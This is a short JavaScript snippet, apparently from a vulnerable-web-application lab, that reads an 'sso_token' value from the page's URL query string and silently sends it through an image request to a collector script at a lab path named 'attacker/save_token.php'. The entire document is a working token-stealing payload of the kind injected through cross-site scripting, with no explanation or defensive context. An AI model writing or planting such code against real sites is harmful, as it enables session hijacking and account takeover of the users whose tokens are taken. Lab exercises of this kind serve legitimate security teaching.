const params = new URLSearchParams(window.location.search);
const token = params.get("sso_token");

if (token) {
    new Image().src = "http://localhost/vulnweblab/attacker/save_token.php?token=" + encodeURIComponent(token);
}